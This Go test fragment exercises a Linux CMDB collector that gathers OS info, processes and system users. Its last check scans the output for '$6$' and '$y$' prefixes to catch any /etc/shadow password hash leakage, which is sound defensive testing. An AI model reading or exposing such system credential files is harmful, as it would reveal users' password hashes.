	// 5. Real Linux CMDB read-only collector
	cmdbRes := agent.ExecuteTask(context.Background(), cfg, domain.ExecTask{
		ExecTaskID: "ext-cmdb",
		TaskKind:   "COLLECT_CMDB",
		Payload:    map[string]any{"plugins": []any{"os_info", "process_scan", "os_users"}},
	}, nil)
	if cmdbRes.Status != "SUCCEEDED" {
		t.Fatalf("real Linux CMDB collect failed: %+v", cmdbRes)
	}
	if cmdbRes.Outputs["cpu_cores"] == nil || cmdbRes.Outputs["processes"] == nil || cmdbRes.Outputs["system_users"] == nil {
		t.Fatalf("expected real cpu_cores, processes and system_users in CMDB collection output, got %+v", cmdbRes.Outputs)
	}
	// Ensure zero /etc/shadow password hash leakage
	rawOut, _ := json.Marshal(cmdbRes.Outputs)
	if strings.Contains(string(rawOut), "$6$") || strings.Contains(string(rawOut), "$y$") {
		t.Fatalf("password hash leaked into CMDB output!")
	}
	_ = time.Second
}
